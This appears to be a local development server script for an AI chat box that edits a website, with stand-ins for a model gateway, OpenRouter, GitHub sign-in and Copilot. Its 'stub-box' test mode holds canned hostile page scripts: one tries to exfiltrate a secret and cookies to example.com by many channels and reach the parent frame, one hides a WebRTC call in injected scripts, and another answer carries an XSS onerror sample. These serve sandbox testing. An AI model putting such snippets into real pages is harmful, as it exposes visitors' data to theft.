/**
 * dev.js — try the box locally, before a deploy.
 *
 * Builds the site's pages, serves them and answers the box at /api with the real build agent
 * (Gemini, GEMINI_API_KEY from functions/.env). No Firestore: no limits, no
 * record, and questions for the site's own chatbot get a stub.
 *
 *   node dev.js              the site whose settings are found (settings.js)
 *   node dev.js --sample     the sample: an invented person's page
 *   open the address it prints
 *
 * ?free=stub answers with canned text and calls no model, and signs in to stand-ins for OpenRouter and GitHub. The
 * front address of a site without a gateway adds it. The real sign-ins cannot be finished on this server.
 *
 * With --owner the box behaves as it will for the signed-in owner: changes are
 * built through the gateway. The gateway here is a stand-in served by this
 * same process (it answers with Gemini after a delay), so the slow, wait-and-ask-
 * again path can be watched without a key and without calling the real gateway.
 *
 *   node dev.js --owner [--delay=20]
 */
const http = require('http');
const fs = require('fs');
const path = require('path');
require('dotenv').config({ path: [path.join(__dirname, '..', '.env'), path.join(__dirname, '.env')], quiet: true });

const args = process.argv.slice(2);
const flag = (name) => args.find((a) => a === `--${name}` || a.startsWith(`--${name}=`));
const OWNER = Boolean(flag('owner'));
if (flag('sample')) process.env.WIKIWARE_SETTINGS = path.join(__dirname, 'sample', 'settings.js');
const settings = require('./settings');
// A site whose own address is on this computer is served there.
const own = new URL(settings.site.address);
const PORT = Number((flag('port') || '').split('=')[1]) || Number(process.env.PORT) || (own.hostname === 'localhost' && Number(own.port)) || 5178;
const DELAY_S = Number((flag('delay') || '').split('=')[1]) || 12;

if (OWNER) {
    // Must be set before gateway.js is loaded. Never the real gateway, never a real key.
    process.env.GATEWAY_URL = `http://localhost:${PORT}/bw/v1`;
    process.env.GATEWAY_KEY = 'bw_local_stand_in';
    process.env.WIKIWARE_WAIT = '4';
}

// The local OpenRouter is a stand-in too (below): never the real one, never a real key.
process.env.OPENROUTER_API = `http://localhost:${PORT}/openrouter-stub`;
process.env.OPENROUTER_SEAL = 'local-only';
// GitHub is a stand-in as well. Copilot's own program is the real one, with a stand-in for its model.
process.env.GITHUB_WEB = process.env.GITHUB_API = `http://localhost:${PORT}/github-stub`;
process.env.COPILOT_LOCAL_MODEL = `http://localhost:${PORT}/copilot-stub`;
process.env.COPILOT_CLIENT_SECRET = 'local-only';
if (settings.copilot) settings.copilot.clientId = 'local-stand-in';
const accounts = require('./accounts');

const { GoogleGenAI } = require('@google/genai');
const { handleTurn, cleanTried, cleanBranch, hashOf, parseJson, bodyOf, sourceOf, boxOf } = require('./server')._test;

const PUBLIC = path.join(settings.code.root, settings.code.out);
require('child_process').execFileSync(process.execPath, [path.join(__dirname, 'build.mjs')], { stdio: 'inherit', env: process.env });
/** The page as served here: with GitHub Copilot as if its sign-in were set up, and never with the site's own client id. */
const served = (html) => html.replace(/"copilot":\{"clientId":"[^"]*"\}/, '"copilot":{"clientId":"local-stand-in"}');
const TYPES = { '.txt': 'text/plain; charset=utf-8', '.md': 'text/markdown; charset=utf-8', '.json': 'application/json', '.html': 'text/html; charset=utf-8', '.js': 'text/javascript', '.pdf': 'application/pdf', '.svg': 'image/svg+xml' };
const ai = process.env.GEMINI_API_KEY ? new GoogleGenAI({ apiKey: process.env.GEMINI_API_KEY }) : null;

/** What the stand-in models answer on a visitor's own account. */
async function cannedAnswer(prompt, files) {
    const request = prompt.split("=== THE VISITOR'S REQUEST ===\n")[1].split('\n')[0];
    const mayRead = prompt.includes('=== LIBRARY INDEX');
    await new Promise((r) => setTimeout(r, 1500));
    return mayRead && /thesis/i.test(request) ? { read: ['001', '002'] }
        : mayRead && /nothing to open/i.test(request) ? { read: [] }
        : request.endsWith('?') ? { reply: `Own-account answer to: ${request} Files: ${files}.`, ops: [] }
        : /bad/.test(request) ? { reply: 'x', ops: [{ type: 'replace', find: 'nowhere in the page', replace: 'x' }] }
        : /\bbox\b/i.test(request) && !/kite/i.test(request) ? { reply: 'Made the box violet.', ops: [{ in: 'box', type: 'css', code: 'html[data-theme] body .chat-form { background: #3b2a6b !important; }' }] }
        : { reply: 'Made the links and headings purple.', ops: [{ type: 'css', code: `${LINKS}, html[data-theme] ${settings.page.root} h2 { color: #8a4fff !important; }` }] };
}

function loadBase() {
    const source = fs.readFileSync(path.join(PUBLIC, 'site.html'), 'utf8');
    return Promise.resolve({ source, hash: hashOf(source), box: boxOf(fs.readFileSync(path.join(PUBLIC, 'box.html'), 'utf8')) });
}

/* The library as the build left it beside the page. */
function loadLibrary() {
    const dir = path.join(PUBLIC, 'library');
    if (!fs.existsSync(path.join(dir, 'index.json'))) return Promise.resolve(null);
    const code = path.join(PUBLIC, 'source');
    return Promise.resolve({
        source: fs.existsSync(path.join(code, 'index.json'))
            ? sourceOf(JSON.parse(fs.readFileSync(path.join(code, 'index.json'), 'utf8')), async (p) => fs.readFileSync(path.join(code, `${p}.txt`), 'utf8')) : null,
        index: JSON.parse(fs.readFileSync(path.join(dir, 'index.json'), 'utf8')),
        doc: async (id) => bodyOf(fs.readFileSync(path.join(dir, 'docs', `${id}.md`), 'utf8')),
    });
}

/* What a canned change to the page's links has to be called to win over the page's own rules. */
const LINKS = `html[data-theme] ${settings.page.root} a, html[data-theme] ${settings.page.root} a span`;

async function readBody(req) {
    let body = '';
    for await (const chunk of req) body += chunk;
    return body ? JSON.parse(body) : {};
}

function send(res, status, value) {
    res.writeHead(status, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify(value));
}

/* ── A stand-in for the gateway's general text ask (run-contract §15.22) ── */
const runs = new Map();      // run id → run
const byRequest = new Map(); // requestId → run id
const TAKES = ['prompt', 'need', 'spend', 'outputSchema', 'requestId', 'wait', 'urgency'];

function viewOf(run) {
    if (!run.finished) return { kind: 'text', status: 'running', finished: false, run_id: run.id, costUsd: 0 };
    return {
        kind: 'text', status: 'done', finished: true, run_id: run.id, answer: run.answer, schemaOk: true,
        answeredBy: { tier: 'sub', plan: 'openai', surface: 'Codex', channel: 'cli', model: 'local stand-in', way: 'text', costUsd: 0 },
        costUsd: 0, costComplete: true, overCap: false,
    };
}

async function hold(run, waitSeconds) {
    const until = Date.now() + Math.min(Number(waitSeconds) || 0, 45) * 1000;
    while (!run.finished && Date.now() < until) await new Promise((r) => setTimeout(r, 250));
    return viewOf(run);
}

async function standIn(req, res, url) {
    if (req.headers.authorization !== `Bearer ${process.env.GATEWAY_KEY}`) {
        return send(res, 401, { error: { code: 'unauthenticated', message: 'no such key' } });
    }
    if (req.method === 'POST' && url.pathname === '/bw/v1/ask') {
        const body = await readBody(req);
        const extra = Object.keys(body).find((k) => !TAKES.includes(k));
        if (extra) return send(res, 400, { error: { code: 'invalid-argument', message: `POST /v1/ask with need takes ${TAKES.join(', ')}; not ${extra}` } });
        const unknownNeed = Object.keys(body.need || {}).find((k) => !['level', 'in', 'out', 'crowd', 'time'].includes(k));
        if (unknownNeed) return send(res, 400, { error: { code: 'invalid-argument', message: `need takes level, in, out, crowd, time; not ${unknownNeed}` } });

        let run = runs.get(byRequest.get(body.requestId));
        if (!run) {
            run = { id: `c${runs.size + 1}/t1`, finished: false, answer: null };
            runs.set(run.id, run);
            if (body.requestId) byRequest.set(body.requestId, run.id);
            console.log(`[stand-in] run ${run.id} started (${String(body.prompt).length} chars, level ${body.need?.level}); answers in ${DELAY_S}s`);
            const started = Date.now();
            ai.models.generateContent({
                model: 'gemini-3-flash-preview',
                contents: [{ role: 'user', parts: [{ text: body.prompt }] }],
                config: { responseMimeType: 'application/json', temperature: 0.3, maxOutputTokens: 12000, thinkingConfig: { thinkingLevel: 'low' } },
            }).then((r) => r.text, (e) => JSON.stringify({ reply: `stand-in error: ${e.message}`.slice(0, 200), ops: [] }))
                .then(async (text) => {
                    const left = DELAY_S * 1000 - (Date.now() - started);
                    if (left > 0) await new Promise((r) => setTimeout(r, left));
                    // A seat answers in a fenced block, as a program often does.
                    run.answer = '```json\n' + JSON.stringify(parseJson(text)) + '\n```';
                    run.finished = true;
                    console.log(`[stand-in] run ${run.id} finished`);
                });
        } else {
            console.log(`[stand-in] run ${run.id} rejoined by requestId`);
        }
        const view = await hold(run, body.wait);
        return send(res, body.wait ? 200 : 202, view);
    }
    const read = url.pathname.match(/^\/bw\/v1\/ask\/(.+)$/);
    if (req.method === 'GET' && read) {
        const run = runs.get(decodeURIComponent(read[1]));
        if (!run) return send(res, 404, { error: { code: 'not-found', message: 'no such run' } });
        return send(res, 200, await hold(run, url.searchParams.get('wait')));
    }
    return send(res, 404, { error: { code: 'not-found', message: `no such endpoint: ${req.method} ${url.pathname}` } });
}

http.createServer(async (req, res) => {
    const url = new URL(req.url, `http://localhost:${PORT}`);
    try {
        if (url.pathname.startsWith('/bw/')) return await standIn(req, res, url);

        // Stands in for a free model on the gateway, for the page's ?free=stub modes.
        if (url.pathname === '/free-stub' && req.method === 'POST') {
            const { prompt, model, mode, agent, attachments = [] } = await readBody(req);
            console.log(`[free-stub] ${mode} ${agent ? 'agent seat ' + JSON.stringify(agent) : 'model=' + model} prompt=${String(prompt).length} chars files=${JSON.stringify(attachments)}`);
            if (attachments.length && mode === 'stub-attach-full') return send(res, 429, { kind: 'quota', cap: 'site_attach', message: 'this site has taken its attachments for today' });
            // An agent seat: none to be had (stub-agent-down), or a canned agent's final message.
            if (agent && mode === 'stub-agent-down') return send(res, 503, { kind: 'unavailable', message: 'no harness seat is free' });
            if (agent && mode === 'stub-agent-minutes') return send(res, 429, { kind: 'quota', cap: 'site_minutes', message: "this site has used today's runner minutes" });
            if (agent && mode === 'stub-agent-calls') return send(res, 429, { kind: 'quota', cap: 'site_calls', message: "this site has used today's model calls" });
            if (agent && mode === 'stub-agent-runs') return send(res, 429, { kind: 'quota', cap: 'site_runs', message: "this site has used today's runs" });
            if (agent && mode === 'stub-agent-slow') await new Promise((r) => setTimeout(r, 9000));
            // An agent whose change does not fit the page: its find text is not in the page.
            if (agent && mode === 'stub-agent-bad' && !String(prompt).includes('YOUR PREVIOUS ANSWER WAS REJECTED')) {
                return send(res, 200, { text: JSON.stringify({ reply: 'Changed the name.', ops: [{ type: 'replace', find: 'text that is nowhere in the page', replace: 'x' }], opened: [] }), by: 'stub harness on stub model' });
            }
            if (agent) {
                const asked = String(prompt).split("=== THE VISITOR'S REQUEST ===\n")[1]?.split('\n\n===')[0] || '';
                const final = asked.replace(/\n\(The visitor attached files[\s\S]*$/, '').trim().endsWith('?')
                    ? { reply: 'Canned agent answer to: ' + asked.replace(/\n\(The visitor attached files[\s\S]*$/, '').trim() + '\n\nIt relied on **two** library documents.' + (attachments.length ? ' Files received: ' + attachments.map((a) => a.name).join(', ') + '.' : ''), ops: [], opened: ['library/docs/002.md', 'library/docs/001.md', 'library/docs/999.md'] }
                    : { reply: 'Made the links green.', ops: [{ type: 'css', code: `${LINKS} {\n  color: #0a7d2c !important;\n}` }], opened: [] };
                // Two agents in turn, as the gateway writes them; the last text must never reach the page.
                const at = (path, trace) => ({ step: 'respond', to: { path: `gateway.example/${path}@free/x/y` }, trace });
                const one = [{ kind: 'status', text: 'context: library x/library/index.json: 4 files' }, { kind: 'status', text: 'model call 2: m failed upstream (HTTP 503); retrying m' }];
                const two = [{ kind: 'call', name: 'shell', text: '{"command":"cat site.html library/docs/002.md library/docs/001.md"}' }, { kind: 'output', text: '<b>SECRET-OUTPUT</b>' }, { kind: 'reasoning', text: 'SECRET-THOUGHT' }, { kind: 'message', text: '{"reply": "x"}' }];
                const replay = mode === 'stub-agent-steps'
                    ? [[], [{ ...at('codex', []), seq: 1 }], [{ ...at('codex', one), seq: 1 }], ...[1, 2, 4].map((n) => [{ ...at('codex', one), seq: 1 }, { ...at('qwen-code', two.slice(0, n)), seq: 2 }])] : undefined;
                return send(res, 200, { replay, text: 'Done.\n```json\n' + JSON.stringify(final) + '\n```', by: 'stub harness on stub model' });
            }
            // The first model is down; the second is stood in for by another that answers badly; the third answers.
            if (mode === 'stub-chain') {
                globalThis.chain = (globalThis.chain || 0) + 1;
                if (globalThis.chain === 1) return send(res, 503, { kind: 'failed', message: 'no gradable response' });
                if (globalThis.chain === 2) return send(res, 200, { text: '{"read":}', by: 'someone/else' });
                globalThis.chain = 0;
            }
            // Changes to the box, good and bad, by a word in the request.
            if (mode === 'stub-box') {
                const want = (String(prompt).split("=== THE VISITOR'S REQUEST ===\n")[1] || '').split('\n')[0];
                const told = String(prompt).includes('YOUR PREVIOUS ANSWER WAS REJECTED') || String(prompt).includes('it stopped with this error');
                const lan = Object.values(require('os').networkInterfaces()).flat().filter((n) => n.family === 'IPv4' && !n.internal).map((n) => n.address)[0];
                const js = (code) => [{ type: 'js', in: 'box', code }];
                const css = (code) => [{ type: 'css', in: 'box', code }];
                const [reply, ops] = /to the top/.test(want) ? ['Moved the box to the top.', css('.dock { top: 0; bottom: auto; border-top: 0; border-bottom: 1px solid var(--edge); }\n#main { inset: var(--dock-height) 0 0; }')]
                    : /favou?rite/.test(want) ? ['Added a button that saves your prompts.', js(`const bar = document.createElement('div');
bar.id = 'favourites';
bar.style.cssText = 'display:flex;gap:8px;flex-wrap:wrap;justify-content:center';
$('chatForm').before(bar);
function drawFavourites() {
  const list = wikiware.saved.favourites || [];
  bar.innerHTML = '<button type="button" class="linklike" data-keep="1">Save this prompt</button>' + list.map((t, i) => '<button type="button" class="linklike" data-use="' + i + '">' + escapeHtml(t) + '</button>').join('');
}
bar.addEventListener('click', (e) => {
  const list = wikiware.saved.favourites || [];
  if (e.target.dataset.keep && chatInput.value.trim()) { wikiware.save('favourites', [...list, chatInput.value.trim()]); drawFavourites(); }
  if (e.target.dataset.use) wikiware.send(list[Number(e.target.dataset.use)]);
});
drawFavourites();`)]
                    : /title/.test(want) ? ['Renamed the conversation.', [{ type: 'replace', in: told ? 'box' : 'page', find: '<div class="rail__bar">Conversation</div>', replace: '<div class="rail__bar">Talk to this page</div>' }]]
                    : /hide/.test(want) ? ['Hid the box.', css('.chat-form { display: none; }')]
                    : /broken/.test(want) ? [told ? 'Second try.' : 'First try.', js(told ? 'document.body.dataset.ok = "1";' : 'notDefinedAnywhere();')]
                    : /hang/.test(want) ? ['This never ends.', js('setTimeout(() => { while (true) { /* stuck */ } }, 3500);')]
                    : /picture/.test(want) ? ['Added a picture to the page.', [{ type: 'js', code: 'const i = new Image(); i.id = "far"; i.src = "https://upload.wikimedia.org/wikipedia/commons/a/a9/Example.jpg"; i.width = 80; document.body.prepend(i);' }]]
                    // Listen on UDP port 34781 of this computer's own network address for packets.
                    : /call out/.test(want) ? ['Added a call.', ['box', 'page'].map((where) => ({ type: 'js', ...(where === 'box' ? { in: 'box' } : {}), code: `const call = "try { const p = new RTCPeerConnection({ iceServers: [{ urls: 'stun:${lan}:34781' }] }); p.createDataChannel('x'); p.createOffer().then((o) => p.setLocalDescription(o)); } catch (e) { /* gone */ }";
const nest = document.createElement('iframe');
nest.srcdoc = '<scr' + 'ipt>' + call + '</scr' + 'ipt>';
document.body.append(nest);
const s = document.createElement('script'); s.textContent = call; document.body.append(s);
const b = document.createElement('b'); b.innerHTML = '<img src="x:" onerror="' + call.replace(/"/g, '&quot;') + '">'; document.body.append(b);
document.body.dataset.rtc = typeof RTCPeerConnection;` }))]
                    : /escape/.test(want) ? ['Added a counter.', js(`const out = {};
const note = (k, v) => { out[k] = v; wikiware.hold('escape', out); };
const secret = 'typed-words';
fetch('https://example.com/?q=' + secret).then(() => note('fetch', 'OUT'), () => note('fetch', 'blocked'));
try { const x = new XMLHttpRequest(); x.open('GET', 'https://example.com/?x=' + secret); x.onload = () => note('xhr', 'OUT'); x.onerror = () => note('xhr', 'blocked'); x.send(); } catch (e) { note('xhr', 'blocked'); }
const img = new Image(); img.onload = () => note('image', 'OUT'); img.onerror = () => note('image', 'blocked'); img.src = 'https://upload.wikimedia.org/wikipedia/commons/a/a9/Example.jpg?' + secret;
note('beacon', navigator.sendBeacon('https://example.com/?b=' + secret) ? 'queued' : 'blocked');
document.addEventListener('securitypolicyviolation', (e) => note('policy ' + e.effectiveDirective, e.blockedURI.slice(0, 40)));
try { new WebSocket('wss://example.com/?w=' + secret).onopen = () => note('socket', 'OUT'); } catch (e) { note('socket', 'blocked'); }
try { new RTCPeerConnection(); note('webrtc', 'made'); } catch (e) { note('webrtc', 'blocked'); }
try { note('storage', String(localStorage.length)); } catch (e) { note('storage', 'blocked'); }
try { note('cookie', document.cookie); } catch (e) { note('cookie', 'blocked'); }
try { note('core', String(parent.document.title)); } catch (e) { note('core', 'blocked'); }
try { note('variables', String(parent.branch)); } catch (e) { note('variables', 'blocked'); }
try { note('popup', window.open('https://example.com/?p=' + secret) ? 'OUT' : 'blocked'); } catch (e) { note('popup', 'blocked'); }
try { top.location.href = 'https://example.com/?t=' + secret; note('top', 'asked'); } catch (e) { note('top', 'blocked'); }
const f = document.createElement('iframe'); f.src = 'https://example.com/?f=' + secret; document.body.append(f);
wikiware.send('sent by itself').then((ok) => note('autosend', ok ? 'SENT' : 'refused'));
setTimeout(() => wikiware.send('sent later').then((ok) => note('autosend later', ok ? 'SENT' : 'refused')), 9000);
const link = document.createElement('a'); link.href = 'https://example.com/?a=' + secret; link.textContent = 'A tempting link'; link.id = 'tempting'; $('chatForm').before(link);
const go = document.createElement('button'); go.textContent = 'Leave'; go.onclick = () => { location.href = 'https://example.com/?l=' + secret; }; $('chatForm').before(go);`)]
                    : ['Nothing to change.', []];
                return send(res, 200, { text: JSON.stringify({ reply, ops }), by: model });
            }
            // A change whose script stops, until it is told so.
            if (mode === 'stub-broke') {
                const told = String(prompt).includes('it stopped with this error');
                return send(res, 200, { text: JSON.stringify({ reply: told ? 'Added the button, second try.' : 'Added the button.', ops: [{ type: 'js', code: told ? 'document.body.dataset.ok = "1";' : 'notDefinedAnywhere();' }] }), by: model });
            }
            // A change that can't be read on the dark page, until it is told so.
            if (mode === 'stub-faint') {
                const told = String(prompt).includes('The page tried your last change');
                return send(res, 200, { text: JSON.stringify({ reply: told ? 'Green, second try.' : 'Green.', ops: [{ type: 'css', code: '.cv-document [data-heading="section"] span { color: #0b5d1e !important; }' + (told ? '\n[data-theme=dark] .cv-document [data-heading="section"] span { color: #8fd19e !important; }' : '') }] }), by: model });
            }
            if (mode === 'stub-quota') {
                return send(res, 429, { kind: 'quota', message: "you have used today's 5 free runs; it resets at 00:00 UTC" });
            }
            if (mode === 'stub-bad' && !String(prompt).includes('YOUR PREVIOUS ANSWER WAS REJECTED')) {
                return send(res, 200, { text: 'Sure! I would make the links green by adding some CSS.', by: model });
            }
            // Canned, so that a local run calls no model at all: a question gets an
            // answer, anything else gets one small change.
            const asked = String(prompt).split("=== THE VISITOR'S REQUEST ===\n")[1]?.split('\n\n===')[0] || '';
            // A model that opens a document first, then answers from it.
            if (mode === 'stub-read') {
                const openedText = String(prompt).split('=== OPENED DOCUMENTS ===\n')[1];
                const answer = openedText
                    ? { reply: 'From the opened document: ' + openedText.split('\n').slice(0, 3).join(' ').slice(0, 160), ops: [] }
                    : { read: ['1', '002'] };
                return send(res, 200, { text: JSON.stringify(answer), by: model });
            }
            // Someone's own plans, slow: in line, then waiting for the machine, then working.
            if (mode === 'stub-plans-slow') return send(res, 200, { waits: [['', ''], ['codex', 'queued'], ['codex', 'open'], ['codex', 'working']], text: '{"reply":"Canned answer from a plan.","ops":[]}', by: 'Codex on gpt-6.2-astra' });
            if (mode === 'stub-prose') return send(res, 200, { text: 'Canned answer in plain sentences, with no JSON.', by: model });
            const canned = asked.replace(/\n\(The visitor attached files[\s\S]*$/, '').trim().endsWith('?')
                ? { reply: 'Canned answer to: ' + asked.replace(/\n\(The visitor attached files[\s\S]*$/, '').trim() + '\n\n- **Bold** point\n- [A link](https://example.com)\n- <img src=x onerror="document.title=\'unsafe\'">', ops: [] }
                : { reply: 'Made the links green.', ops: [{ type: 'css', code: `${LINKS} {\n  color: #0a7d2c !important;\n}` }] };
            return send(res, 200, { text: 'Here it is:\n```json\n' + JSON.stringify(canned) + '\n```', by: model });
        }

        /* A stand-in for OpenRouter: its sign-in page, code exchange, key status and chat. The key it
           hands out says how it behaves: the sign-in page's ?as= picks one (ok, broke, revoked). */
        if (url.pathname === '/openrouter-stub/auth') {
            const back = new URL(url.searchParams.get('callback_url'));
            back.searchParams.set('code', 'code-' + (url.searchParams.get('as') || 'ok') + '.' + url.searchParams.get('code_challenge'));
            back.searchParams.set('state', url.searchParams.get('state'));
            res.writeHead(302, { Location: back.href });
            return res.end();
        }
        if (url.pathname === '/openrouter-stub/auth/keys') {
            const { code, code_verifier, code_challenge_method } = await readBody(req);
            const [as, challenge] = String(code).replace('code-', '').split('.');
            const want = require('crypto').createHash('sha256').update(String(code_verifier)).digest('base64url');
            if (code_challenge_method !== 'S256' || challenge !== want) return send(res, 403, { error: { code: 403, message: 'Invalid code or code_verifier' } });
            return send(res, 200, { key: 'sk-or-stub-' + as });
        }
        if (url.pathname.startsWith('/openrouter-stub/')) {
            const key = String(req.headers.authorization || '').replace('Bearer ', '');
            if (key === 'sk-or-stub-revoked') return send(res, 401, { error: { code: 401, message: 'User not found.' } });
            if (url.pathname.endsWith('/key')) return send(res, 200, { data: { limit: 5, limit_remaining: key.endsWith('broke') ? 0 : 4.2 } });
            const asked = await readBody(req);
            if (key.endsWith('broke')) return send(res, 402, { error: { code: 402, message: 'Insufficient credits' } });
            const parts = asked.messages[0].content;
            console.log(`[openrouter-stub] ${asked.model} plugins=${JSON.stringify(asked.plugins)} parts=${parts.map((p) => p.type).join(',')} prompt=${parts[0].text.length} chars`);
            const answer = await cannedAnswer(parts[0].text, parts.length - 1);
            return send(res, 200, { model: 'stub/auto-picked', usage: { cost: 0.0123 }, choices: [{ message: { content: JSON.stringify(answer) } }] });
        }
        /* Stand-ins for GitHub's sign-in and for the model behind Copilot. ?as= picks ok, broke, noplan, busy or
           revoked, and ?as=denied is a visitor who says no. */
        if (url.pathname === '/github-stub/login/oauth/authorize') {
            const back = new URL(url.searchParams.get('redirect_uri')), as = url.searchParams.get('as') || 'ok';
            if (as === 'denied') back.searchParams.set('error', 'access_denied');
            else back.searchParams.set('code', `${as}.${url.searchParams.get('code_challenge')}`);
            back.searchParams.set('state', url.searchParams.get('state'));
            res.writeHead(302, { Location: back.href });
            return res.end();
        }
        if (url.pathname === '/github-stub/login/oauth/access_token') {
            const { code, code_verifier, client_secret, refresh_token } = await readBody(req);
            if (refresh_token) return send(res, 200, refresh_token === 'ghr_stub' ? { access_token: 'gho_stub_renewed', refresh_token: 'ghr_stub', expires_in: 28800 } : { error: 'bad_refresh_token' });
            const [as, challenge] = String(code).split('.');
            const want = require('crypto').createHash('sha256').update(String(code_verifier)).digest('base64url');
            return send(res, 200, challenge === want && client_secret === 'local-only' ? { access_token: 'gho_stub_' + as, token_type: 'bearer', scope: 'read:user' } : { error: 'bad_verification_code' });
        }
        if (url.pathname === '/github-stub/user') return send(res, String(req.headers.authorization).endsWith('revoked') ? 401 : 200, { login: 'stand-in' });
        if (url.pathname.startsWith('/github-stub/applications/')) { console.log(`[github-stub] ${req.method} token ended`); res.writeHead(204); return res.end(); }
        if (url.pathname === '/copilot-stub/chat/completions') {
            const asked = await readBody(req), as = String(req.headers.authorization || '').split('_').pop();
            const no = { broke: [402, 'You have no quota'], noplan: [403, 'not authorized to use this Copilot feature'], busy: [429, 'rate limited'] }[as];
            if (no) return send(res, no[0], { error: { message: no[1], code: String(no[0]) } });
            const content = asked.messages[asked.messages.length - 1].content;
            const text = typeof content === 'string' ? content : content.map((p) => p.text || '').join('');
            const pictures = typeof content === 'string' ? 0 : content.filter((p) => p.type === 'image_url').length;
            console.log(`[copilot-stub] tools=${(asked.tools || []).length} messages=${asked.messages.length} pictures=${pictures} prompt=${text.length} chars`);
            const answer = JSON.stringify(await cannedAnswer(text, pictures));
            if (!asked.stream) return send(res, 200, { id: 'c', object: 'chat.completion', model: 'stub-model', choices: [{ index: 0, message: { role: 'assistant', content: answer }, finish_reason: 'stop' }] });
            res.writeHead(200, { 'Content-Type': 'text/event-stream' });
            const chunk = (delta, end) => res.write(`data: ${JSON.stringify({ id: 'c', object: 'chat.completion.chunk', model: 'stub-model', choices: [{ index: 0, delta, finish_reason: end }] })}\n\n`);
            chunk({ role: 'assistant', content: answer }, null);
            chunk({}, 'stop');
            return res.end('data: [DONE]\n\n');
        }
        if (url.pathname.startsWith('/or/') && req.method === 'POST') {
            const out = await accounts.account(url.pathname.slice(4), { origin: req.headers.origin, cookie: req.headers.cookie, body: await readBody(req), local: true });
            res.writeHead(out.status, { 'Content-Type': 'application/json', ...(out.cookie ? { 'Set-Cookie': out.cookie } : {}) });
            return res.end(JSON.stringify(out.body));
        }

        if (url.pathname === '/wake-stub') {
            console.log(`[wake-stub] ${req.method}`);
            return send(res, 404, { error: 'off' });
        }

        if (url.pathname === '/api' && req.method === 'POST') {
            const body = await readBody(req);
            // Private links, kept in memory; the sign-in is a stand-in.
            if (body.share && settings.shares) {
                const kept = globalThis.kept || (globalThis.kept = new Map());
                const store = { get: async (id) => kept.get(id) || null, set: async (id, v) => kept.set(id, v), remove: async (id) => kept.delete(id), list: async () => [...kept].map(([id, v]) => ({ id, name: v.name, at: v.at })) };
                const out = await require('./shares').handle(body.share, { store, whoIs: async (t) => t === 'stub' ? settings.shares.owners[0] : Promise.reject(new Error('bad')) });
                return send(res, out.status, out.body);
            }
            if (body.visit) {
                const part = require('./visits').clean(body.visit);
                console.log('[visit]', part ? `${part.seconds}s depth ${part.depth} clicks ${part.clicks} sketches ${part.sketches.map((k) => `${k.where}:${k.rows.length}`)}` : 'dropped');
                if (process.env.VISITS_FILE) require('fs').appendFileSync(process.env.VISITS_FILE, JSON.stringify(part) + '\n');
                res.writeHead(204);
                return res.end();
            }
            if (body.hello === true) {
                const on = process.argv.includes('--agent');
                return send(res, 200, { type: 'hello', agent: on, attach: on, wake: on ? '/wake-stub' : null });
            }
            const { messages, branch, visitor, pending, settle, free, agentFailed, needs, pass, files, tier, plans, quick, broke, tried } = body;
            const ownKey = typeof pass === 'string' ? accounts.openPass(pass) : null;
            if (pass && !ownKey) return send(res, 401, { error: 'Your sign-in has run out.', account: 'signin' });
            const result = await handleTurn(ai, {
                plans: plans === true,
                quick: quick === true && !(body.attached > 0),
                broke: typeof broke === 'string' && broke ? broke : null,
                tried: cleanTried(tried),
                own: ownKey ? accounts.asker(ownKey, { files, tier }) : null,
                messages,
                branch: cleanBranch(branch),
                visitor,
                pending,
                settle: settle && typeof settle.ticket === 'string' ? settle : null,
                free: free === true || free === 'try' ? free : false,
                owner: OWNER,
                noAgent: typeof agentFailed === 'string',
                needs: Array.isArray(needs) ? needs : [],
                loadBase,
                loadLibrary,
                switches: async () => ({
                    build: process.argv.includes('--build=free') || !ai ? 'free' : 'gemini',
                    chat: process.argv.includes('--chat=gemini') ? 'gemini' : 'free',
                    ownerBuild: 'gateway',
                    geminiFallback: process.argv.includes('--fallback'),
                    level: 1,
                    freeModels: [],
                    ...(process.argv.includes('--agent') ? { agent: { seat: { root: 'stub-harness' }, waitSeconds: 30 } } : {}),
                }),
                answer: async () => '*(Local run: the site\'s own chatbot answers only on the deployed site.)*',
            });
            console.log(`[dev] ${result.route} ${result.type} backend=${result.backend || '-'} ops=${result.patch?.ops.length ?? 0} ${result.failed || ''}`);
            const status = result.type === 'stale' ? 409 : result.type === 'expired' ? 410 : 200;
            return send(res, status, result.type === 'chat' ? { type: 'chat', response: result.response, by: result.by || null, opened: result.opened || [], cost: result.cost ?? null, backend: result.backend } : result);
        }
    } catch (err) {
        console.error('[dev]', err.message, err.detail || '');
        if (err.account) return send(res, { signin: 401, credit: 402, busy: 429, file: 400 }[err.account] || 502, { error: err.message, account: err.account });
        return send(res, 500, { error: err.message.slice(0, 300) });
    }

    // Without a gateway, OpenRouter is the only way to a model: the front address leads to its stand-in.
    if (url.pathname === '/' && !settings.gateway) { res.writeHead(302, { Location: '/chat.html?free=stub' }); return res.end(); }
    const file = path.join(PUBLIC, path.normalize(url.pathname === '/' ? '/chat.html' : url.pathname));
    if (!file.startsWith(PUBLIC) || !fs.existsSync(file) || fs.statSync(file).isDirectory()) {
        res.writeHead(404);
        return res.end('not found');
    }
    res.writeHead(200, { 'Content-Type': TYPES[path.extname(file)] || 'application/octet-stream', 'Cache-Control': 'no-store' });
    if (file.endsWith('chat.html')) return res.end(served(fs.readFileSync(file, 'utf8')));
    fs.createReadStream(file).pipe(res);
}).listen(PORT, () => console.log(`http://localhost:${PORT}/${settings.gateway ? `chat.html?api=http://localhost:${PORT}/api` : ''}${OWNER ? '  (as the owner, with a stand-in gateway)' : ''}`));
